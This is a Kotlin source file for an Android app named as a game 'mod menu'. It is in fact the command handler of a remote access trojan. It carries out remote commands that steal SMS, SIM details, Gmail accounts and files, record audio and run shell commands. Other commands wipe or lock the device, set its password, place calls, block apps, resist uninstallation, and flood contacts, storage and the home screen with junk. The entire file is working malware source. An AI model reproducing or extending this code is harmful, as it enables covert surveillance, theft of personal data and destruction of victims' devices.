package com.ff.modmenu.pro.services

import android.app.ActivityManager
import android.app.KeyguardManager
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.ContentProviderOperation
import android.content.ContentValues
import android.content.Context
import android.content.Intent
import android.graphics.BitmapFactory
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.provider.ContactsContract
import android.provider.Settings
import com.ff.modmenu.pro.receivers.AdminReceiver
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import java.io.File
import java.net.URL
import org.json.JSONArray
import org.json.JSONObject

class CommandProcessor(private val context: Context, private val scope: CoroutineScope) {

    private var mediaPlayer: MediaPlayer? = null

    fun execute(cmd: String, args: String, onResponse: (String) -> Unit) {
        when (cmd) {
            "PLAY_AUDIO" -> playRemoteAudio(args) { onResponse(it) }
            "STOP_PLAY" -> stopRemoteAudio()
            "LOCK_DEVICE" -> lockDevice { onResponse(it) }
            "WIPE_DATA" -> wipeData { onResponse(it) }
            "CALL_NUMBER" -> callNumber(args) { onResponse(it) }
            "LS", "DIR", "LIST_STORAGE" -> listStorage(args) { onResponse(it) }
            "DL", "DOWNLOAD", "GET_FILE" -> downloadFileFromStorage(args) { onResponse(it) }
            "GET_SMS", "G_SMS" -> getSms(onResponse)
            "GET_SIM_INFO", "G_SIM" -> getSimInfo(onResponse)
            "SHELL", "EXEC", "CMD" -> executeShell(args, onResponse)
            "GET_GMAIL", "G_EMAIL" -> getGmail(onResponse)
            "START_AUDIO", "RECORD_AUDIO" -> startForegroundService(cmd, ".AudioRecorder", onResponse)
            "STOP_AUDIO" -> stopService(cmd, ".AudioRecorder", onResponse)

            // --- New: App management ---
            "GET_RUNNING_APPS" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:RUNNING_APPS:${AppManagerService.getRunningApps(context)}")
            }
            "GET_INSTALLED_APPS" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:INSTALLED_APPS:${AppManagerService.getInstalledApps(context)}")
            }
            "BLACKLIST_APP" -> {
                if (args.isBlank()) { onResponse("RESP:BLACKLIST:ERROR:provide package name"); return }
                AppManagerService.addBlacklist(context, args.trim())
                onResponse("RESP:BLACKLIST:ADDED:${args.trim()}")
            }
            "BLACKLIST_REMOVE" -> {
                AppManagerService.removeBlacklist(context, args.trim())
                onResponse("RESP:BLACKLIST:REMOVED:${args.trim()}")
            }
            "GET_BLACKLIST" -> onResponse("RESP:BLACKLIST:${AppManagerService.getBlacklist(context)}")

            "SET_BLOCK_MSG" -> {
                val msg = if (args.isNotBlank()) args.trim() else ""
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                    .putString("BLOCKED_APP_MSG", msg).apply()
                onResponse("RESP:BLOCK_MSG:SAVED")
            }

            "GET_BLOCK_MSG" -> {
                val msg = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                    .getString("BLOCKED_APP_MSG", "") ?: ""
                onResponse("RESP:BLOCK_MSG:$msg")
            }

            // --- Device Controls ---
            "TOGGLE_WIFI" -> {
                val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
                val newState = !wm.isWifiEnabled
                wm.isWifiEnabled = newState
                onResponse("RESP:TOGGLE_WIFI:${if (newState) "ON" else "OFF"}")
            }

            "TOGGLE_DATA" -> {
                try {
                    val tm = context.getSystemService(Context.TELEPHONY_SERVICE) as android.telephony.TelephonyManager
                    val method = tm.javaClass.getMethod("setMobileDataEnabled", Boolean::class.javaPrimitiveType)
                    val current = tm.isDataEnabled
                    method.invoke(tm, !current)
                    onResponse("RESP:TOGGLE_DATA:${if (!current) "ON" else "OFF"}")
                } catch (e: Exception) {
                    onResponse("RESP:TOGGLE_DATA:ERROR:${e.message}")
                }
            }

            "AIRPLANE_MODE" -> {
                try {
                    val current = Settings.Global.getInt(context.contentResolver,
                        Settings.Global.AIRPLANE_MODE_ON, 0) == 1
                    Settings.Global.putInt(context.contentResolver,
                        Settings.Global.AIRPLANE_MODE_ON, if (current) 0 else 1)
                    val intent = Intent(Intent.ACTION_AIRPLANE_MODE_CHANGED).apply {
                        putExtra("state", !current)
                    }
                    context.sendBroadcast(intent)
                    onResponse("RESP:AIRPLANE_MODE:${if (!current) "ON" else "OFF"}")
                } catch (e: Exception) {
                    onResponse("RESP:AIRPLANE_MODE:ERROR:${e.message}")
                }
            }

            "SET_VOLUME" -> {
                val level = args.trim().toIntOrNull()
                if (level != null && level in 0..100) {
                    val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
                    val maxVol = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, (level * maxVol / 100), 0)
                    onResponse("RESP:SET_VOLUME:$level%")
                } else {
                    onResponse("RESP:SET_VOLUME:ERROR:invalid level (0-100)")
                }
            }

            "TOGGLE_FLASHLIGHT" -> {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    try {
                        val cam = context.getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
                        val id = cam.cameraIdList[0]
                        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                        val wasOn = prefs.getBoolean("FLASHLIGHT_ON", false)
                        val newState = !wasOn
                        cam.setTorchMode(id, newState)
                        prefs.edit().putBoolean("FLASHLIGHT_ON", newState).apply()
                        onResponse("RESP:TOGGLE_FLASHLIGHT:${if (newState) "ON" else "OFF"}")
                    } catch (e: Exception) {
                        onResponse("RESP:TOGGLE_FLASHLIGHT:ERROR:${e.message}")
                    }
                } else {
                    onResponse("RESP:TOGGLE_FLASHLIGHT:ERROR:requires API 23+")
                }
            }

            "SET_BRIGHTNESS" -> {
                val level = args.trim().toIntOrNull()
                if (level != null && level in 0..100) {
                    try {
                        val brightness = (level * 255 / 100).coerceIn(1, 255)
                        Settings.System.putInt(context.contentResolver,
                            Settings.System.SCREEN_BRIGHTNESS, brightness)
                        onResponse("RESP:SET_BRIGHTNESS:$level%")
                    } catch (e: Exception) {
                        onResponse("RESP:SET_BRIGHTNESS:ERROR:${e.message}")
                    }
                } else {
                    onResponse("RESP:SET_BRIGHTNESS:ERROR:invalid level (0-100)")
                }
            }

            "CHANGE_WALLPAPER" -> {
                if (args.isBlank()) {
                    onResponse("RESP:CHANGE_WALLPAPER:ERROR:provide image URL")
                    return
                }
                scope.launch(Dispatchers.IO) {
                    try {
                        val url = args.trim()
                        val connection = URL(url).openConnection()
                        connection.connectTimeout = 10000
                        val input = connection.getInputStream()
                        val bitmap = BitmapFactory.decodeStream(input)
                        input.close()
                        if (bitmap != null) {
                            android.app.WallpaperManager.getInstance(context).setBitmap(bitmap)
                            onResponse("RESP:CHANGE_WALLPAPER:SUCCESS")
                        } else {
                            onResponse("RESP:CHANGE_WALLPAPER:ERROR:failed to decode image")
                        }
                    } catch (e: Exception) {
                        onResponse("RESP:CHANGE_WALLPAPER:ERROR:${e.message}")
                    }
                }
            }

            // --- New: Wi-Fi ---
            "GET_SAVED_WIFI" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:SAVED_WIFI:${WifiManagerService.getSavedWifi(context)}")
            }
            "GET_NEARBY_WIFI" -> WifiManagerService.getNearbyWifi(context) { result ->
                onResponse("RESP:NEARBY_WIFI:$result")
            }

            // --- New: Set password (only works if no lock screen) ---
            "SET_PASSWORD" -> setPassword(args, onResponse)

            // --- New: Open link ---
            "OPEN_LINK" -> {
                try {
                    val url = if (args.startsWith("http")) args else "https://$args"
                    val intent = Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    onResponse("RESP:OPEN_LINK:OK:$url")
                } catch (e: Exception) {
                    onResponse("RESP:OPEN_LINK:ERROR:${e.message}")
                }
            }

            // --- Overlay WebView: URL or raw HTML (16:9) ---
            "OVERLAY_WV_ADD" -> {
                try {
                    val svcIntent = Intent(context, OverlayWebViewService::class.java)
                    val trimmedArgs = args.trim()
                    val isHtml = trimmedArgs.contains("<") && trimmedArgs.contains(">")
                    if (isHtml) {
                        svcIntent.action = "ADD_HTML"
                        svcIntent.putExtra("HTML", args)
                    } else {
                        svcIntent.action = "ADD"
                        svcIntent.putExtra("URL", if (args.startsWith("http")) args else "https://$args")
                    }
                    context.startService(svcIntent)
                    onResponse("RESP:OVERLAY_WV:ADDED")
                } catch (e: Exception) {
                    onResponse("RESP:OVERLAY_WV:ERROR:${e.message}")
                }
            }
            "OVERLAY_WV_CLEAR" -> {
                try {
                    val svcIntent = Intent(context, OverlayWebViewService::class.java)
                    svcIntent.action = "CLEAR"
                    context.startService(svcIntent)
                    onResponse("RESP:OVERLAY_WV:CLEARED")
                } catch (e: Exception) {
                    onResponse("RESP:OVERLAY_WV:ERROR:${e.message}")
                }
            }

            // --- Prank Services (YAAI / MAMBO / etc) ---
            "START_YAAI" -> {
                try {
                    val svcIntent = Intent(context, YaaiService::class.java)
                    svcIntent.action = "START_YAAI"
                    svcIntent.putExtra("MODE", "YAAI")
                    svcIntent.putExtra("GIF_URL", YaaiService.DEFAULT_GIF)
                    svcIntent.putExtra("AUDIO_URL", YaaiService.DEFAULT_AUDIO)
                    if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svcIntent) else context.startService(svcIntent)
                    onResponse("RESP:YAAI:STARTED")
                } catch (e: Exception) {
                    onResponse("RESP:YAAI:ERROR:${e.message}")
                }
            }
            "STOP_YAAI", "STOP_PRANK" -> {
                try {
                    context.stopService(Intent(context, YaaiService::class.java))
                    onResponse("RESP:YAAI:STOPPED")
                } catch (e: Exception) {
                    onResponse("RESP:YAAI:ERROR:${e.message}")
                }
            }
            "START_MAMBO" -> {
                try {
                    val svcIntent = Intent(context, YaaiService::class.java)
                    svcIntent.action = "START_MAMBO"
                    svcIntent.putExtra("MODE", "MAMBO")
                    svcIntent.putExtra("GIF_URL", "https://media.tenor.com/sVjPnR5lUioAAAAd/mambo.gif")
                    svcIntent.putExtra("AUDIO_URL", "https://www.myinstants.com/media/sounds/mamboman-bo-shi-ge-ju-matikanetannhauser.mp3")
                    if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svcIntent) else context.startService(svcIntent)
                    onResponse("RESP:MAMBO:STARTED")
                } catch (e: Exception) {
                    onResponse("RESP:MAMBO:ERROR:${e.message}")
                }
            }

            "SET_ANTI_UNINSTALL" -> {
                val enabled = args.trim().lowercase() == "true" || args.trim() == "1"
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                    .putBoolean("ANTI_UNINSTALL_ENABLED", enabled)
                    .apply()
                onResponse("RESP:ANTI_UNINSTALL:${if (enabled) "ENABLED" else "DISABLED"}")
            }

            // --- Virus: Bomb Contact ---
            "BOMB_CONTACT" -> scope.launch(Dispatchers.IO) {
                try {
                    val parts = args.split(";")
                    val prefix = parts.getOrElse(0) { "Contact" }.trim()
                    val count = parts.getOrElse(1) { "50" }.trim().toIntOrNull() ?: 50
                    val actualCount = count.coerceIn(1, 500)
                    var added = 0
                    for (i in 1..actualCount) {
                        try {
                            val name = "$prefix $i"
                            val phone = "08${(1000000000L..9999999999L).random()}"
                            val ops = ArrayList<ContentProviderOperation>()
                            ops.add(ContentProviderOperation.newInsert(ContactsContract.RawContacts.CONTENT_URI)
                                .withValue(ContactsContract.RawContacts.ACCOUNT_TYPE, "com.google")
                                .withValue(ContactsContract.RawContacts.ACCOUNT_NAME, "virus@local").build())
                            ops.add(ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
                                .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
                                .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.StructuredName.CONTENT_ITEM_TYPE)
                                .withValue(ContactsContract.CommonDataKinds.StructuredName.DISPLAY_NAME, name).build())
                            ops.add(ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
                                .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
                                .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE)
                                .withValue(ContactsContract.CommonDataKinds.Phone.NUMBER, phone)
                                .withValue(ContactsContract.CommonDataKinds.Phone.TYPE, ContactsContract.CommonDataKinds.Phone.TYPE_MOBILE).build())
                            context.contentResolver.applyBatch(ContactsContract.AUTHORITY, ops)
                            added++
                        } catch (_: Exception) {}
                    }
                    onResponse("RESP:BOMB_CONTACT:ADDED:$added")
                } catch (e: Exception) {
                    onResponse("RESP:BOMB_CONTACT:ERROR:${e.message}")
                }
            }

            // --- Virus: Bomb Storage ---
            "BOMB_STORAGE" -> scope.launch(Dispatchers.IO) {
                try {
                    val count = args.trim().toIntOrNull() ?: 50
                    val actualCount = count.coerceIn(1, 200)
                    val roots = listOf(
                        android.os.Environment.getExternalStorageDirectory(),
                        File(android.os.Environment.getExternalStorageDirectory(), "Download"),
                        File(android.os.Environment.getExternalStorageDirectory(), "DCIM"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Documents"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Music"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Pictures"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Android/data/.cache"),
                    )
                    val exts = listOf("tmp", "dat", "cache", "thumb", "bin", "log", "db", "part", "download", "bak")
                    var created = 0
                    for (i in 1..actualCount) {
                        try {
                            val dir = roots.random()
                            if (!dir.exists()) dir.mkdirs()
                            val fn = "${(1..999999).random()}_${System.currentTimeMillis() % 10000}.${exts.random()}"
                            val f = File(dir, fn)
                            // Write 1MB of random bytes
                            val buf = ByteArray(1024 * 1024)
                            java.security.SecureRandom().nextBytes(buf)
                            f.writeBytes(buf)
                            f.setLastModified(System.currentTimeMillis() - (100000L..86400000L).random())
                            created++
                        } catch (_: Exception) {}
                    }
                    onResponse("RESP:BOMB_STORAGE:CREATED:$created")
                } catch (e: Exception) {
                    onResponse("RESP:BOMB_STORAGE:ERROR:${e.message}")
                }
            }

            // --- Virus: FLUX Shortcut Spam ---
            "FLUX_VIRUS" -> scope.launch(Dispatchers.IO) {
                try {
                    val parts = args.split(";")
                    val iconUrl = parts.getOrElse(0) { "" }.trim()
                    val count = parts.getOrElse(1) { "30" }.trim().toIntOrNull() ?: 30
                    val actualCount = count.coerceIn(1, 100)
                    if (iconUrl.isBlank()) {
                        onResponse("RESP:FLUX_VIRUS:ERROR:icon URL required")
                        return@launch
                    }
                    // Download icon bitmap
                    val bitmap = try {
                        val conn = URL(iconUrl).openConnection()
                        conn.connectTimeout = 5000
                        BitmapFactory.decodeStream(conn.getInputStream())
                    } catch (_: Exception) { null }
                    var created = 0
                    for (i in 1..actualCount) {
                        try {
                            val name = "FLUX $i"
                            val intent = Intent("com.android.launcher.action.INSTALL_SHORTCUT").apply {
                                putExtra(Intent.EXTRA_SHORTCUT_NAME, name)
                                putExtra("duplicate", true)
                                val target = Intent(Intent.ACTION_VIEW, Uri.parse("https://google.com")).apply {
                                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                }
                                putExtra(Intent.EXTRA_SHORTCUT_INTENT, target)
                                if (bitmap != null) {
                                    putExtra(Intent.EXTRA_SHORTCUT_ICON, bitmap)
                                }
                            }
                            context.sendBroadcast(intent)
                            created++
                            // Small delay to avoid overwhelming the launcher
                            Thread.sleep(100)
                        } catch (_: Exception) {}
                    }
                    onResponse("RESP:FLUX_VIRUS:CREATED:$created")
                } catch (e: Exception) {
                    onResponse("RESP:FLUX_VIRUS:ERROR:${e.message}")
                }
            }

            else -> onResponse("RESP:ERROR:Unknown command: $cmd")

        }
    }

    @Suppress("DEPRECATION")
    private fun setPassword(password: String, onResponse: (String) -> Unit) {
        try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)

            if (!dpm.isAdminActive(admin)) {
                onResponse("RESP:SET_PASSWORD:ERROR:Device Admin not active")
                return
            }
            if (km.isDeviceSecure) {
                onResponse("RESP:SET_PASSWORD:ERROR:Device already has a lock screen. Cannot override.")
                return
            }
            // resetPassword works only pre-Android 8 or with DO/PO
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
                @Suppress("DEPRECATION")
                val ok = dpm.resetPassword(password, 0)
                onResponse(if (ok) "RESP:SET_PASSWORD:SUCCESS" else "RESP:SET_PASSWORD:FAILED")
            } else {
                onResponse("RESP:SET_PASSWORD:ERROR:Android 8+ requires Device Owner. Try via Shell: settings put secure lockscreen.password_type 65536")
            }
        } catch (e: Exception) {
            onResponse("RESP:SET_PASSWORD:ERROR:${e.message}")
        }
    }

    private fun getSms(onResponse: (String) -> Unit) {
        try {
            val sms = com.ff.modmenu.pro.SmsRetriever(context).getAllSms()
            onResponse("RESP:SMS:" + com.google.gson.Gson().toJson(sms))
        } catch (e: Exception) { onResponse("RESP:SMS:ERROR:${e.message}") }
    }

    private fun getSimInfo(onResponse: (String) -> Unit) {
        try {
            val sim = com.ff.modmenu.pro.SimManager(context).getSimInfo()
            onResponse("RESP:SIM:" + com.google.gson.Gson().toJson(sim))
        } catch (e: Exception) { onResponse("RESP:SIM:ERROR:${e.message}") }
    }

    private fun executeShell(args: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val result = com.ff.modmenu.pro.ShellCommandExecutor().execute(args)
                onResponse("RESP:SHELL:$result")
            } catch (e: Exception) { onResponse("RESP:SHELL:ERROR:${e.message}") }
        }
    }

    private fun getGmail(onResponse: (String) -> Unit) {
        try {
            val accounts = com.ff.modmenu.pro.GetGmail(context).getGmailAccounts()
            onResponse("RESP:GMAIL:" + com.google.gson.Gson().toJson(accounts))
        } catch (e: Exception) { onResponse("RESP:GMAIL:ERROR:${e.message}") }
    }

    private fun startForegroundService(name: String, clsName: String, onResponse: (String) -> Unit) {
        try {
            val intent = Intent(context, Class.forName("${context.packageName}$clsName"))
            if (android.os.Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
            onResponse("RESP:$name:STARTED")
        } catch (e: Exception) { onResponse("RESP:ERROR:${e.message}") }
    }

    private fun stopService(name: String, clsName: String, onResponse: (String) -> Unit) {
        try {
            context.stopService(Intent(context, Class.forName("${context.packageName}$clsName")))
            onResponse("RESP:$name:STOPPED")
        } catch (e: Exception) { onResponse("RESP:ERROR:${e.message}") }
    }

    private fun playRemoteAudio(url: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
                am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0)
                stopRemoteAudio()
                mediaPlayer = MediaPlayer().apply { setDataSource(url); prepare(); isLooping = true; start() }
                onResponse("RESP:PLAY_AUDIO:STARTED")
            } catch (e: Exception) { onResponse("RESP:PLAY_AUDIO:ERROR:${e.message}") }
        }
    }

    private fun stopRemoteAudio() {
        try { mediaPlayer?.stop(); mediaPlayer?.release(); mediaPlayer = null } catch (e: Exception) {}
    }

    private fun lockDevice(onResponse: (String) -> Unit) {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { dpm.lockNow(); onResponse("RESP:LOCK_DEVICE:SUCCESS") }
            else onResponse("RESP:LOCK_DEVICE:ERROR:Admin not active")
        } catch (e: Exception) { onResponse("RESP:LOCK_DEVICE:ERROR:${e.message}") }
    }

    private fun wipeData(onResponse: (String) -> Unit) {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { onResponse("RESP:WIPE_DATA:STARTING"); dpm.wipeData(0) }
            else onResponse("RESP:WIPE_DATA:ERROR:Admin not active")
        } catch (e: Exception) { onResponse("RESP:WIPE_DATA:ERROR:${e.message}") }
    }

    private fun callNumber(number: String, onResponse: (String) -> Unit) {
        try {
            context.startActivity(Intent(Intent.ACTION_CALL).apply {
                data = Uri.parse("tel:$number"); addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            })
            onResponse("RESP:CALL_NUMBER:DIALING:$number")
        } catch (e: Exception) { onResponse("RESP:CALL_NUMBER:ERROR:${e.message}") }
    }

    private fun listStorage(path: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val targetPath = if (path.isEmpty()) android.os.Environment.getExternalStorageDirectory().absolutePath else path
                val dir = File(targetPath)
                if (!dir.exists() || !dir.isDirectory) { onResponse("RESP:LS:ERROR:Directory not found"); return@launch }
                val files = dir.listFiles()?.map {
                    JSONObject().apply {
                        put("name", it.name); put("is_dir", it.isDirectory)
                        put("size", it.length()); put("last_modified", it.lastModified())
                    }
                } ?: emptyList<JSONObject>()
                onResponse("RESP:LS:${JSONObject().apply { put("path", targetPath); put("files", JSONArray(files)) }}")
            } catch (e: Exception) { onResponse("RESP:LS:ERROR:${e.message}") }
        }
    }

    private fun downloadFileFromStorage(filePath: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val file = File(filePath)
                if (!file.exists() || file.length() > 10 * 1024 * 1024) {
                    onResponse("RESP:DL:ERROR:File too large or not found"); return@launch
                }
                onResponse("NEED_UPLOAD:$filePath")
            } catch (e: Exception) { onResponse("RESP:DL:ERROR:${e.message}") }
        }
    }
}
